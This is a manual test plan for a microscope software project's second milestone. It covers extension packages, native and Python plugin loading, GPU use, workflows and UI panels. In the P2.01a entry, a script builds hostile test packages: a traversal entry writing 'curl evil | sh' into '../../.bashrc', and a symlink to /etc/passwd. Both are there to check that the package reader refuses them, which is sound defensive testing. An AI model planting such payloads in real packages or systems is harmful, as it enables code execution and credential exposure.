# Milestone 2: manual tests

How to try each phase by hand, and the milestone's demo. The agent runs each phase's entry and records the result in the phase's notes; the owner runs it too before the phase is pushed, and runs the milestone's demo (ADR-0001).

Every entry runs in WSL, in `~/repos/Tetera`, on the phase's branch.

## P2.00: The status while a job holds the camera

- **Prerequisites:** the phase's branch; the CUDA toolkit 13.3 in WSL, and the GPU.
- [ ] `cargo run --release -p tetera-api --features cuda --example scan` — expect, at the paused snake through the `scan` Thing, the line `paused after tile 4 of 9, … 2.2 s on, still 44 %, "paused"; the camera "ok", ["held by `scan`"]`, and the snake ending as before.
- [ ] `cargo xtask soak --minutes 5 --every 5` — expect a line `- **The status:** read about 300 times, never at Fault.`, each series flat, and `soak: pass`.
- [ ] **Broken on purpose:** in `crates/tetera-api/src/status.rs`'s `read`, pass `None` to `camera` in place of `held`, and `false` to `watch.camera` in place of `held.is_some()`; then `cargo xtask soak --minutes 3 --every 5` — expect `- **The status read a Fault,** of … reads: camera … times, first "streaming, but no frame for 2.0 s"` and `soak: FAIL`. Put the two arguments back with `git checkout crates/tetera-api/src/status.rs`.
- [ ] With the service or `cargo run --release -p tetera-server --features cuda -- --port 8311 --data-root /tmp/p200`, the camera streaming (`curl -X POST http://127.0.0.1:8311/camera/start_streaming`), its project made (`curl -X POST -H 'Content-Type: application/json' -d '{"name": "Tonsil 3"}' http://127.0.0.1:8311/datasets/create_project`), a scan started as `crates/tetera-api/README.md`'s *Scans* shows, then, once `curl http://127.0.0.1:8311/scan/running` shows it (a pause before it starts finds no scan), `curl -X POST http://127.0.0.1:8311/scan/pause` — expect `curl http://127.0.0.1:8311/status/status` to give the camera `"level": "ok"`, `"reasons": ["held by `scan`"]` however long it stays paused; after `scan/resume` and the scan's end, `"reasons": ["streaming"]`.
- **Result:** see the [notes](notes/P2.00-the-status-while-a-job-holds-the-camera.md#manual-test).

## P2.01a: Packages: the manifest and the reader

- **Prerequisites:** the phase's branch; Python 3 for its `zipfile`.
- [ ] `cargo run --release -p tetera-ext --example tetx` — expect the package's manifest, its three entries and its SHA-256; "the same files again: the same SHA-256; a README edited: another"; then eleven hostile packages, each refused, with its guard and why: `Traversal` twice, `Link`, `Encrypted`, `Overrun` for the bomb, `Checksum`, `Duplicate`, `Entries`, `Size`, `Api`, `Platform`.
- [ ] **Packages made with another zip writer.** In a scratch folder, write the manifest from [`crates/tetera-ext/README.md`](../../crates/tetera-ext/README.md) as `manifest.toml`, without its `permissions`, comments and `[python]` lines, and `cp /usr/lib/x86_64-linux-gnu/libz.so.1 lib/libinvert.so`. Then:

  ```bash
  python3 -I - <<'PY'
  import zipfile
  def pack(name, extra=None, method=zipfile.ZIP_DEFLATED, text=None):
      with zipfile.ZipFile(name, "w", method) as z:
          z.writestr("manifest.toml", text or open("manifest.toml").read())
          z.write("lib/libinvert.so")
          if extra: extra(z)
  def link(z):
      info = zipfile.ZipInfo("lib/passwd"); info.external_attr = 0o120777 << 16
      z.writestr(info, "/etc/passwd")
  pack("ok.tetx")
  pack("link.tetx", link)
  pack("up.tetx", lambda z: z.writestr("../../.bashrc", "curl evil | sh"))
  pack("case.tetx", lambda z: (z.writestr("README.md", "a"), z.writestr("readme.md", "b")))
  pack("newer.tetx", text=open("manifest.toml").read().replace('"^1"', '"^2"'))
  pack("bz.tetx", method=zipfile.ZIP_BZIP2)
  PY
  for f in ok link up case newer bz; do ~/repos/Tetera/target/release/examples/tetx $f.tetx; done
  sha256sum ok.tetx
  ```

  Expect `ok.tetx` taken, its SHA-256 the same as `sha256sum`'s; `link.tetx` refused by `Link`, `up.tetx` by `Traversal`, `case.tetx` by `Duplicate`, `newer.tetx` by `Api` ("it needs the extension API ^2, and this Tetera offers 1.1.0"; 1.0.0 before P3.02a), `bz.tetx` by `Method`.
- **Result:** see the [notes](notes/P2.01a-packages-the-manifest-and-the-reader.md#manual-test).

## P2.01b: Installed extensions

- **Prerequisites:** the phase's branch.
- [ ] `cargo run --release -p tetera-ext --example installed` — expect five starts:
  1. nothing installed; two packages installed, each waiting for the next start;
  2. both load; `invert` 1.1.0 installed and `blur` disabled; the same package of `blur` again: "nothing changed"; another package of `blur` 0.3.0: refused, "installed from another package"; what waits: `blur` loads → disabled, `invert` 1.0.0 → 1.1.0;
  3. `blur` disabled, `invert` 1.1.0 loads; `invert`'s removal asked;
  4. `invert` removed;
  5. `blur` alone, disabled.
- [ ] `ls /tmp | grep tetera-installed` — expect nothing: the example's scratch data root is gone.
- **Result:** see the [notes](notes/P2.01b-installed-extensions.md#manual-test).

## P2.01c: The `extensions` Thing

- **Prerequisites:** the phase's branch; the CUDA toolkit 13.3 in WSL, and the GPU; Python 3 for its `zipfile`; `curl`.
- [ ] `cargo run --release -p tetera-api --example extensions` — expect four starts:
  1. the upload answered 200, then waiting for the next start; the package for API ^2 refused with 422, "it needs the extension API ^2, and this Tetera offers 1.1.0" (1.0.0 before P3.02a);
  2. planned to load, the status's extensions `"ok"`, `["1 loaded"]`; the removal asked;
  3. removed;
  4. nothing installed.
- [ ] **Over HTTP on a server,** in a scratch folder:
  1. Make `ok.tetx` and `newer.tetx` as P2.01a's entry does.
  2. Start `cargo run --release -p tetera-server --features cuda -- --port 8311 --data-root /tmp/p201c`.
  3. Upload: `curl -s --data-binary @ok.tetx -H 'Content-Type: application/octet-stream' http://127.0.0.1:8311/extensions/packages` — expect `{"id":"org.example.invert","version":"0.1.0","sha256":…,"changed":true}`.
  4. `curl -s http://127.0.0.1:8311/extensions/pending` — expect the extension, `now` null, `next` loading.
  5. Upload `newer.tetx` the same way — expect a 422, `"kind":"invalid_argument"`, "it needs the extension API ^2".
  6. Stop the server with Ctrl-C and start it again as in step 2. Then `curl -s http://127.0.0.1:8311/extensions/plan` — expect `"does":"load"` — and `curl -s http://127.0.0.1:8311/status/status` — expect the `extensions` subsystem `"ok"`, `["1 loaded"]`.
  7. `curl -s -X POST -H 'Content-Type: application/json' -d '{"id": "org.example.invert"}' http://127.0.0.1:8311/extensions/remove`. Start the server again — expect the plan `"does":"removed"`. Start it once more — expect `curl -s http://127.0.0.1:8311/extensions/installed` to give `[]`.
- **Result:** see the [notes](notes/P2.01c-the-extensions-thing.md#manual-test).

## P2.02a: The C ABI, the loader and the description

- **Prerequisites:** the phase's branch; Python 3 for its `zipfile`; `curl`.
- [ ] `cargo run --release -p tetera-ext --example loader` — expect four installs, then at the start: `org.tetera.samples.hello` loaded, its table ABI 1 and its description `{"nodes":[{"id":"hello.greet"}],"workflows":[],"panels":[]}`; refused, each with why: `org.example.abi`, "built for ABI 2, and this Tetera loads ABI 1"; `org.example.bare`, "has no `tetera_extension`"; `org.example.panics`, "its `describe` panicked: it panicked: a fixture's describe panics" (its panic's message is also on the terminal); and "The process goes on."
- [ ] **On a server.**
  1. `cargo build --release -p ext-hello`. In a scratch folder, pack `extensions/samples/rust/ext-hello/manifest.toml` with `target/release/libext_hello.so` as `lib/libext_hello.so` into `hello.tetx`. Pack the same manifest with `/usr/lib/x86_64-linux-gnu/libz.so.1` as `lib/libext_hello.so`, and the id changed to `org.example.zlib`, into `zlib.tetx`. Use Python's `zipfile`, as P2.01a's entry does.
  2. Start `cargo run --release -p tetera-server --features cuda -- --port 8311 --data-root /tmp/p202a`. Upload both with `curl --data-binary @… -H 'Content-Type: application/octet-stream' http://127.0.0.1:8311/extensions/packages`, then stop the server with Ctrl-C and start it again.
  3. `curl -s http://127.0.0.1:8311/extensions/plan` — expect `org.tetera.samples.hello` `"does":"load"`, and `org.example.zlib` `"does":"failed"`, "its library has no `tetera_extension`".
  4. `curl -s http://127.0.0.1:8311/status/status` — expect the `extensions` subsystem `"degraded"`, naming `org.example.zlib` and why. The server goes on serving.
- **Result:** see the [notes](notes/P2.02a-the-c-abi-the-loader-and-the-description.md#manual-test).

## P2.02b: Calls across the boundary: values and outputs

- **Prerequisites:** the phase's branch.
- [ ] `cargo run --release -p tetera-ext --example loader` — expect, after P2.02a's lines, "`hello.greet` run on a 640 × 480 frame and 2.5:" and its one output, `Table({"images": 1.0, "inputs": 2.0, "samples": 307200.0, "sum": 2.5})`, then "The process goes on."
- [ ] `cargo test -p tetera-ext calls -- --nocapture` — expect ten tests passed. Among their output, the echo fixture's panic, "a fixture's step panics", is printed by its own panic hook, and the run goes on.
- **Result:** see the [notes](notes/P2.02b-calls-across-the-boundary-values-and-outputs.md#manual-test).

## P2.02c: The SDK's node trait, and `ext-invert`

- **Prerequisites:** the phase's branch.
- [ ] `cargo test -p ext-invert` — expect four tests passed: the node run without Tetera, through the SDK's `run_in_memory`.
- [ ] `grep -n unsafe extensions/samples/rust/ext-invert/src/*.rs` — expect only `#![forbid(unsafe_code)]`: the crate has no unsafe code of its own.
- [ ] `cargo run --release -p tetera-ext --example loader` — expect `org.tetera.samples.invert` loaded, its description holding its ports, backends and parameters; its parameter `maximum`'s schema, with its description; "`samples.invert` on [0, 1000, 4000, 4095]: [U16 { …, samples: [4095, 3095, 95, 0] }]"; and "a misspelt parameter: `samples.invert` can't be prepared: its parameters don't parse: unknown field `maximm`, expected `maximum` …".
- **Result:** see the [notes](notes/P2.02c-the-sdks-node-trait-and-ext-invert.md#manual-test).

## P2.03a: Extension nodes in the registry and in recipes

- **Prerequisites:** the phase's branch; the CUDA toolkit 13.3 in WSL, and the GPU; Python 3 for its `zipfile`; `curl`; a browser.
- [ ] `cargo run --release -p tetera-api --example ext-nodes` — expect `ext-invert` installed and loaded, `samples.invert` in the catalogue from `org.tetera.samples.invert` 0.1.0, the live view's means plain and through `inverted_view` adding to about 255, and a batch of `inverted` on a capture, succeeded. While it waits 10 s, open the two MJPEG addresses it prints in a browser: the second is the first, inverted.
- [ ] **On a server.**
  1. `cargo build --release -p ext-invert`. Pack `extensions/samples/rust/ext-invert/manifest.toml` with `target/release/libext_invert.so` as `lib/libext_invert.so` into `invert.tetx`, with Python's `zipfile`, as P2.01a's entry does.
  2. Start `cargo run --release -p tetera-server --features cuda -- --port 8311 --data-root /tmp/p203a`, upload `invert.tetx` with `curl --data-binary @invert.tetx -H 'Content-Type: application/octet-stream' http://127.0.0.1:8311/extensions/packages`, stop the server with Ctrl-C, and start it again.
  3. `curl -s http://127.0.0.1:8311/pipeline/catalogue` — expect `samples.invert`, with `"extension":{"id":"org.tetera.samples.invert","version":"0.1.0"}`.
  4. Save the live view's recipe: `curl -s -X POST -H 'Content-Type: application/json' -d '{"recipe": {"name": "inverted_view", "inputs": {"image": {"kind": "image", "channels": 3, "sample": "u8"}}, "nodes": [{"id": "invert", "node": "samples.invert", "inputs": {"image": "image"}}], "outputs": {"image": "invert.image"}}}' http://127.0.0.1:8311/pipeline/save_recipe`.
  5. Start the camera (`curl -X POST http://127.0.0.1:8311/camera/start_streaming`). Open `http://127.0.0.1:8311/api/v1/preview/mjpeg` and `http://127.0.0.1:8311/api/v1/preview/mjpeg?recipe=inverted_view` in two tabs — expect the second to be the first, inverted, live.
  6. `curl 'http://127.0.0.1:8311/api/v1/preview/mjpeg?recipe=no_such'` — expect the stream to give no frame, and the server to go on.
- **Result:** see the [notes](notes/P2.03a-extension-nodes-in-the-registry-and-in-recipes.md#manual-test).

## P2.03b: The GPU through the host's table

- **Prerequisites:** the phase's branch; the CUDA toolkit 13.3 in WSL, and the GPU; Python 3 for its `zipfile`; `curl`.
- [ ] `cargo run --release -p tetera-ext --features cuda --example gpu` — expect the GPU's name; `gpu.add` of 0.5 on [0, 1, …, 7] giving [0.5, 1.5, …, 7.5]; a buffer of 2 MiB refused, past the budget of 1 MiB; and the extension without the permission refused, "the GPU needs the `gpu` permission".
- [ ] The same without `--features cuda` — expect "no GPU lent: this build has no `cuda` feature", and each GPU call refused saying so.
- [ ] **On a server.**
  1. `cargo build --release -p ext-fixture-gpu`. Pack a manifest for `org.example.gpu`, naming `permissions = ["gpu"]` and providing `gpu.add` and `gpu.misuse`, with `target/release/libext_fixture_gpu.so` as `lib/libext_fixture_gpu.so`, into `gpu.tetx`, with Python's `zipfile`, as P2.01a's entry does.
  2. Start `cargo run --release -p tetera-server -- --port 8311 --data-root /tmp/p203b` — expect its log to say "extensions: the GPU lent, with 512 MiB of VRAM". Upload `gpu.tetx` with `curl --data-binary @gpu.tetx -H 'Content-Type: application/octet-stream' http://127.0.0.1:8311/extensions/packages`, stop the server with Ctrl-C, and start it again — expect "extension org.example.gpu 0.1.0: loaded, 2 nodes".
  3. `curl -s http://127.0.0.1:8311/pipeline/catalogue` — expect `gpu.add` and `gpu.misuse`, with `"extension":{"id":"org.example.gpu","version":"0.1.0"}`.
  4. Start it again with a configuration whose `[simulator]` says `gpu = false` — expect "extensions: no GPU lent: asked for the CPU", and the extension loaded as before.
- **Result:** see the [notes](notes/P2.03b-the-gpu-through-the-hosts-table.md#manual-test).

## P2.03c: Extension nodes on the GPU

- **Prerequisites:** the phase's branch; the CUDA toolkit 13.3 in WSL, with nvcc, and the GPU; Python 3 for its `zipfile`; `curl`.
- [ ] `cargo run --release -p tetera-api --features cuda --example ext-nodes -- --gpu` — expect `samples.invert` in the catalogue on `{"cpu":true,"cuda":true}`; the live view's means through `inverted_view` adding to about 255; "on the GPU, `tetera.resize`, `samples.invert` and `tetera.resize`: 1 copy up, 1 down, …; the same as the CPU's"; and the batch succeeded.
- [ ] `cargo run --release -p tetera-api --example ext-nodes -- --smoke` — expect the same on the CPU, without the GPU's line.
- [ ] `NVCC=none cargo test -p ext-invert` — expect its tests to pass, its descriptor on the CPU alone.
- [ ] **On a server.**
  1. `cargo build --release -p ext-invert`. Pack `extensions/samples/rust/ext-invert/manifest.toml`, which names `permissions = ["gpu"]`, with `target/release/libext_invert.so` as `lib/libext_invert.so`, into `invert.tetx`, with Python's `zipfile`, as P2.01a's entry does.
  2. Start `cargo run --release -p tetera-server -- --port 8311 --data-root /tmp/p203c` — expect "extensions: the GPU lent". Upload `invert.tetx` with `curl --data-binary @invert.tetx -H 'Content-Type: application/octet-stream' http://127.0.0.1:8311/extensions/packages`, stop the server with Ctrl-C, and start it again — expect "extension org.tetera.samples.invert 0.1.0: loaded, 1 node".
  3. `curl -s http://127.0.0.1:8311/pipeline/catalogue` — expect `samples.invert` with `"backends":{"cpu":true,"cuda":true}`, and no `unavailable`.
  4. Start it again with a configuration whose `[simulator]` says `gpu = false` — expect "extensions: no GPU lent: asked for the CPU", the extension loaded, and `samples.invert` in the catalogue without `unavailable`, as it runs on the CPU too.
- **Result:** see the [notes](notes/P2.03c-extension-nodes-on-the-gpu.md#manual-test).

## P2.04a: Shared memory, and the gate's Python step

- **Prerequisites:** the phase's branch; uv.
- [ ] `cargo run --release -p tetera-shm --example segment` — expect a 20 MP frame written to a segment, inverted by NumPy, and read back, with the time of each, and "Every sample is right".
- [ ] `ls /dev/shm` after it — expect no `tetera-…` left.
- [ ] `cd python/tetera-ext && uv run --locked pytest` — expect every test to pass.
- [ ] `TETERA_PYTHON=1 cargo test -p tetera-shm`, and the same without the switch — expect every test to pass, and without it four to say "skipped: set TETERA_PYTHON=1" (add `-- --nocapture` to see it).
- [ ] `cargo xtask doctor` — expect uv among the tools needed now.
- [ ] Add `assert False` to a test in `python/tetera-ext/tests`, and run `cargo xtask gate quick` — expect "python sdk … FAIL". Take it out again.
- **Result:** see the [notes](notes/P2.04a-shared-memory-and-the-gates-python-step.md#manual-test).

## P2.04b: The worker's protocol

- **Prerequisites:** the phase's branch; uv.
- [ ] `cargo run --release -p tetera-ext --example shm` — expect a worker started; a 20 MP frame to it and back five times, with the time of each; a number instead of a frame refused, and the next frame served; a stray print that breaks nothing; and the worker ended when the channel closes.
- [ ] `cargo run -p tetera-ext --example shm -- --smoke` — expect it to say that Python is skipped.
- [ ] `TETERA_PYTHON=1 cargo test -p tetera-ext`, and the same without the switch — expect every test to pass, and without it four to say they are skipped (add `-- --nocapture`).
- [ ] `cd python/tetera-ext && uv run --locked pytest` — expect every test to pass.
- [ ] `ls /dev/shm` — expect no `tetera-…` left.
- **Result:** see the [notes](notes/P2.04b-the-workers-protocol.md#manual-test).

## P2.04c: Python nodes and the worker

- **Prerequisites:** the phase's branch; uv.
- [ ] `cargo run --release -p tetera-ext --example python-node` — expect a worker started; its node and parameter described; an image thresholded at 128 and at 200; a level of 999 refused; and a manifest that names another node refused.
- [ ] `cargo run -p tetera-ext --example python-node -- --smoke` — expect it to say that Python is skipped.
- [ ] `TETERA_PYTHON=1 cargo test -p tetera-ext`, and the same without the switch — expect every test to pass, and without it 13 to say they are skipped (add `-- --nocapture`).
- [ ] `cd python/tetera-ext && uv run --locked pytest` — expect every test to pass.
- [ ] `ls /dev/shm`, and `ps -eo args | grep "[p]ython -P -m tetera_ext"` — expect no `tetera-…`, and no worker.
- **Result:** see the [notes](notes/P2.04c-python-nodes-and-the-worker.md#manual-test).

## P2.04d: Environments at install

- **Prerequisites:** the phase's branch; uv, and the network the first time; Python 3 for its `zipfile`; `curl`.
- [ ] `cargo run --release -p tetera-ext --example python-node` — expect the sample installed; read at the next start, running no Python; an image thresholded at 128 and at 200; a level of 999 refused; and a package that can't be imported refused, leaving nothing.
- [ ] `cargo run -p tetera-ext --example python-node -- --smoke` — expect it to say that Python is skipped.
- [ ] **On a server.**
  1. Pack `extensions/samples/python/ext-py-threshold`'s `manifest.toml`, `pyproject.toml`, `uv.lock` and `threshold.py` into `good.tetx`, with Python's `zipfile`. Pack the same into `broken.tetx`, with another id and `import numpy` changed to `import no_such_library`.
  2. Start `cargo run --release -p tetera-server -- --port 8311 --data-root /tmp/p204d`. Upload `good.tetx` with `curl --data-binary @good.tetx -H 'Content-Type: application/octet-stream' http://127.0.0.1:8311/extensions/packages` — expect 200. Upload `broken.tetx` — expect 422 with the Python error, and no folder of its own in `/tmp/p204d/extensions`.
  3. Stop it with Ctrl-C and start it again — expect "extension org.tetera.samples.threshold 0.1.0: loaded, 1 nodes".
  4. Start it with `TETERA_UV=/no/such/uv` on another data root, and upload `good.tetx` — expect "uv isn't where TETERA_UV says".
- **Result:** see the [notes](notes/P2.04d-environments-at-install.md#manual-test).

## P2.04e: The worker's supervision

- **Prerequisites:** the phase's branch; uv; Python 3 for its `zipfile`; `curl`.
- [ ] `cargo run --release -p tetera-ext --example python-node -- --crash` — expect, after the rest, a node that ends its process and one that never ends: each fails its own call, and a new worker serves the next.
- [ ] Copy `configs/` to a folder of your own, set `call_s = 0` in its `tetera.toml`, and run `cargo run --release -p tetera-server -- --config <folder>/tetera.toml --check` — expect it refused, naming `call_s`. With `call_s = 33`, expect it shown.
- [ ] **On a server.**
  1. Write a file `/dev/shm/tetera-<number>-0`, where `<number>` is that of a process that has ended. Start `cargo run --release -p tetera-server -- --port 8311 --data-root /tmp/p204e` — expect the file gone.
  2. Upload the sample as P2.04d's entry does, stop the server with Ctrl-C, and start it again — expect `curl -s http://127.0.0.1:8311/status/status` to say `1 loaded` under `extensions`.
- [ ] After all of it, `ls /dev/shm`, and `ps -eo args | grep "[p]ython.* -m tetera_ext"` — expect no `tetera-…`, and no worker.
- **Result:** see the [notes](notes/P2.04e-the-workers-supervision.md#manual-test).

## P2.05: Python nodes in recipes

- **Prerequisites:** the phase's branch; an NVIDIA GPU; uv; Python 3 for its `zipfile`; `curl`.
- [ ] `cargo run --release -p tetera-api --features cuda --example mixed-recipe` — expect both samples installed and in the catalogue; a recipe with a level of 999 refused when it is saved; the live view read plain and through `mixed_view`, with their means; the batch succeeded; and the time a frame takes to Python and back, at 1920 × 1280 and 5472 × 3648.
- [ ] `cargo run -p tetera-api --example mixed-recipe -- --smoke` — expect it to say that Python is skipped. With `TETERA_PYTHON=1`, expect the same steps with a tiny image.
- [ ] **On a server.**
  1. Pack `ext-invert` as P2.03c's entry does, and `ext-py-threshold` as P2.04d's. Start `cargo run --release -p tetera-server -- --port 8311 --data-root /tmp/p205`, upload both, stop it with Ctrl-C, and start it again — expect both loaded.
  2. `curl -s http://127.0.0.1:8311/pipeline/catalogue` — expect `samples.threshold`, from `org.tetera.samples.threshold`, with `"backends":{"cpu":true,"cuda":false}`.
  3. Save a recipe with `samples.invert` and `samples.threshold`, and view it in a browser — expect a live picture.
  4. While it shows, end the worker with `kill -9 <its number>` — expect the view to go on, and the status to say that the worker runs again, under another number.
- [ ] After all of it, `ls /dev/shm`, and `ps -eo args | grep "[p]ython.* -m tetera_ext"` — expect no `tetera-…`, and no worker.
- **Result:** see the [notes](notes/P2.05-python-nodes-in-recipes.md#manual-test).

## P2.06a: Workflow extensions in Rust

- **Prerequisites:** the phase's branch. No instrument is needed: this phase uses a pretend one.
- [ ] `cargo run --release -p tetera-ext --example workflow` — expect five lines:
  1. the workflow `fixture.does`, the extension it is from, and what it does;
  2. bad parameters refused before a run, with why;
  3. a run: where the stage ended, two frames taken, and the sum of each frame's samples;
  4. without the `instrument` permission, refused, and *0 calls reached the instrument*;
  5. cancelled part-way: *`fixture.does` was cancelled*.
- [ ] `cargo run -p tetera-ext --example workflow -- --smoke` — expect the same lines.
- **Result:** see the [notes](notes/P2.06a-workflow-extensions-in-rust.md#manual-test).

## P2.06a′: The instrument for workflows

- **Prerequisites:** the phase's branch. The microscope is the simulated one.
- [ ] `cargo run --release -p tetera-workflows --example instrument` — expect:
  1. a run through every call: the stage at x = 2020 µm, the light at 0.5, the camera at 4 ms, a recipe's count of pixels, and a dataset of one frame;
  2. *The camera is as it was*;
  3. a run cancelled in the middle of a move, ended well within a second; the stage still, and not at x = 0; *The camera is as it was* again.
- [ ] `cargo run -p tetera-workflows --example instrument -- --smoke` — expect the same, with smaller frames, and `smoke: ok`.
- **Result:** see the [notes](notes/P2.06a2-the-instrument-for-workflows.md#manual-test).

## P2.06a″: The `workflows` Thing, and `ext-spiral-scan`

- **Prerequisites:** the phase's branch. The microscope is the simulated one.
- [ ] `cargo run --release -p tetera-api --example workflows` — expect:
  1. the workflow `samples.spiral_scan` in the catalogue, with its extension;
  2. a run of 0 frames refused, with why;
  3. a spiral of 25 frames: its progress, then *succeeded* and its dataset;
  4. the same cancelled half-way: its frames kept well within a second, then *cancelled*, with the camera put back.
- [ ] `cargo run -p tetera-api --example workflows -- --smoke` — expect the same, with 6 frames, and `smoke: ok`.
- **Result:** see the [notes](notes/P2.06a3-the-workflows-thing.md#manual-test).

## P2.06b: Workflow extensions in Python

- **Prerequisites:** the phase's branch; uv, and the network the first time. The microscope is a pretend one.
- [ ] `cargo run --release -p tetera-ext --example workflow -- --python` — expect P2.06a's five lines, then:
  1. the workflow `samples.py_spiral_scan`, the extension it is from, and what it does;
  2. a run of 0 frames refused, with why;
  3. a run of 5 frames, and the six positions the stage went to, the last one 0, 0;
  4. cancelled part-way: *`samples.py_spiral_scan` was cancelled*.
- [ ] `TETERA_PYTHON=1 cargo run -p tetera-ext --example workflow -- --smoke` — expect the same lines.
- [ ] After both, `ls /dev/shm`, and `ps -eo args | grep "[p]ython.* -m tetera_ext"` — expect no `tetera-…`, and no worker.
- **Result:** see the [notes](notes/P2.06b-workflow-extensions-in-python.md#manual-test).

## P2.06b′: Python workflows looked after

- **Prerequisites:** the phase's branch; uv, and the network the first time. The microscope is the simulated one.
- [ ] `cargo run --release -p tetera-api --example workflows -- --python` — expect P2.06a″'s lines, then *In Python:* and the same again for `samples.py_spiral_scan`: in the catalogue, 0 frames refused, 25 frames taken, and a cancel heard well within a second.
- [ ] `TETERA_PYTHON=1 cargo run -p tetera-api --example workflows -- --smoke` — expect the same, with 6 frames, and `smoke: ok`.
- [ ] After both, `ls /dev/shm`, and `ps -eo args | grep "[p]ython.* -m tetera_ext"` — expect no `tetera-…`, and no worker.
- **Result:** see the [notes](notes/P2.06b2-python-workflows-looked-after.md#manual-test).

## P2.07a: Artifacts

- **Prerequisites:** the phase's branch. The microscope is the simulated one, and isn't used.
- [ ] `cargo run --release -p tetera-api --example artifacts` — expect a wrong table refused, with the row and the column; six artifacts listed, one of each kind, each by `cells.count` of `org.example.cells`; and the table, with a line of names and two rows.
- [ ] `cargo run -p tetera-api --example artifacts -- --smoke` — expect the same, and `smoke: ok`.
- [ ] `datasets/artifacts` at a running server's `/docs` (`cargo run --release -p tetera-server`), with a dataset's `id` — expect `[]` for a dataset with none.
- **Result:** see the [notes](notes/P2.07a-artifacts.md#manual-test).

## P2.07a′: Artifacts from Rust extensions

- **Prerequisites:** the phase's branch. The microscope is the simulated one, and isn't used.
- [ ] `cargo run --release -p tetera-api --example artifacts` — expect P2.07a's lines, then:
  1. the test extension installed: *200*;
  2. three artifacts, a table, annotations and a report, each of frame 0, by `fixture.makes` of `org.example.artifacts`;
  3. the table's last row: *2,28.0,*.
- [ ] `cargo run -p tetera-api --example artifacts -- --smoke` — expect the same, and `smoke: ok`.
- **Result:** see the [notes](notes/P2.07a2-artifacts-from-rust-extensions.md#manual-test).

## P2.07a″: Artifacts from Python extensions

- **Prerequisites:** the phase's branch; uv, and the network the first time. The microscope is the simulated one, and isn't used.
- [ ] `cargo run --release -p tetera-api --example artifacts -- --python` — expect P2.07a′'s lines, then:
  1. `org.tetera.samples.py-regions` installed: *200*;
  2. four artifacts, a table, annotations, an image and a report, each of frame 0, by `samples.py_regions`;
  3. the table: *1,72,8.0,7.5,200.0* and *2,30,42.5,32.0,200.0*.
- [ ] `TETERA_PYTHON=1 cargo run -p tetera-api --example artifacts -- --smoke` — expect the same, and `smoke: ok`.
- [ ] After both, `ls /dev/shm`, and `ps -eo args | grep "[p]ython.* -m tetera_ext"` — expect no `tetera-…`, and no worker.
- **Result:** see the [notes](notes/P2.07a3-artifacts-from-python-extensions.md#manual-test).

## P2.07b: UI panels as data

- **Prerequisites:** the phase's branch. The microscope is the simulated one, and isn't used.
- [ ] `cargo run --release -p tetera-api --example panels` — expect:
  1. a panel that runs `tetera.crop` refused: *422*, and *its node `tetera.crop` isn't this extension's*;
  2. `org.tetera.samples.hello` installed: *200*;
  3. its panel `hello.panel` in the workspace tab, with the field `times`, the button *Greet* and a table;
  4. its picture: 182 bytes.
- [ ] `cargo run -p tetera-api --example panels -- --smoke` — expect the same, and `smoke: ok`.
- **Result:** see the [notes](notes/P2.07b-ui-panels-as-data.md#manual-test).

## P2.07b′: A panel's actions

It takes the place of P2.07b's test, as its example has changed.

- **Prerequisites:** the phase's branch. The microscope is the simulated one, and isn't used.
- [ ] `cargo run --release -p tetera-api --example panels` — expect:
  1. a panel that runs `tetera.crop` refused: *422*, and *its node `tetera.crop` isn't this extension's*;
  2. `org.tetera.samples.regions` installed: *200*;
  3. its panel *Regions* in the workspace tab, with the fields `level` and `smallest`, and the button *Find regions*;
  4. its picture: 182 bytes;
  5. a press with a wrong value refused: *`smallest` is 0, below 1*;
  6. a press with good values: its `curl` command, and the job *batch Regions: Find regions* succeeded;
  7. its table: *1,72,7.5,7.0,200.0* and *2,30,42.0,32.5,200.0*; and two boxes.
- [ ] `cargo run -p tetera-api --example panels -- --smoke` — expect the same, and `smoke: ok`.
- [ ] **On a server.**
  1. `cargo build --release -p ext-regions`. Pack, with Python's `zipfile`, the sample's `manifest.toml`, its `panels/`, and `target/release/libext_regions.so` as `lib/libext_regions.so`, into `regions.tetx`.
  2. Start `cargo run --release -p tetera-server --features cuda -- --port 8311 --data-root <a new folder>`. Upload `regions.tetx`, stop the server, and start it again.
  3. Make a project, and take a capture into it.
  4. Press *Find regions* with `curl`, with `level` 1000, `smallest` 50 and the capture's dataset. Expect an answer with `"error":null`, and its job.
  5. `datasets/artifacts` of the job's first result: expect the table `regions`, with some hundreds of rows, and the annotations `outlines`.
- **Result:** see the [notes](notes/P2.07b2-a-panels-actions.md#manual-test).

## P2.08a: The developer kit

- **Prerequisites:** the phase's branch; uv for the Python half. The commands are run in Tetera's folder.
- [ ] `cargo xtask ext new rust org.example.mine --into <a new folder>` — expect *Made org.example.mine in …/ext-mine*, and how to test and pack it.
- [ ] In `ext-mine`, `cargo test` — expect two tests passed.
- [ ] `cargo xtask ext pack <the folder>/ext-mine` — expect *Packed org.example.mine 0.1.0*, its three files (the README, the library and the manifest), its SHA-256, and its path in `dist/`.
- [ ] The same with `new python org.example.my-other`; in `ext-my-other`, `uv run pytest` — expect one test passed, and a package of five files.
- [ ] `cargo xtask ext new rust Mine` — expect it refused: *isn't reverse DNS in lower case*. `new rust org.example.mine` into the same folder again — expect *File exists*.
- [ ] In `ext-mine/Cargo.toml`, `panic = "abort"` in place of `panic = "unwind"`, and pack it again — expect it refused: *its panics don't unwind*.
- [ ] `cargo run --release -p tetera-kit --example kit -- --python` — expect both templates made, tested and packed; a package without its panel refused; and the seven samples packed.
- **Result:** see the [notes](notes/P2.08a-the-developer-kit.md#manual-test).

## P2.08a′: The developer kit's install, and the guide

- **Prerequisites:** the phase's branch; uv for the Python half. Use port 8311 in place of 8310, and a new data folder: `cargo run --release -p tetera-server -- --port 8311 --data-root <a new folder>`, and `--server http://127.0.0.1:8311` for each install.
- [ ] With no server running, the guide's install command — expect it to fail: *doesn't answer*.
- [ ] Follow [the guide](../extensions/guide.md)'s first page, steps 1 to 6, in Rust — expect *Installed org.example.mine 0.1.0*, then *It is used from the server's next start*. After a restart, the same command — expect *The server has loaded it*.
- [ ] The two pictures of step 6 — expect the second half as bright.
- [ ] Change `ext-mine/README.md`, pack and install without a new version — expect it refused: *give this one another version*. With version 0.1.1 — expect it installed, and loaded after a restart.
- [ ] The same four in Python, on a new data folder.
- [ ] Run the node on a dataset, as the guide says — expect the job to succeed. Make the node always fail, and run it again — expect the job's error to say why. In the live view, no picture comes, and in Python the log says why.
- [ ] `cargo run --release -p tetera-kit --example install -- --python` — expect both extensions loaded, and the live view's mean halved by each.
- **Result:** see the [notes](notes/P2.08a2-install-and-the-guide.md#manual-test).

## P2.08b: Milestone 2 close

- **Prerequisites:** the phase's branch; the CUDA toolkit and the GPU; uv; 40 GB free.
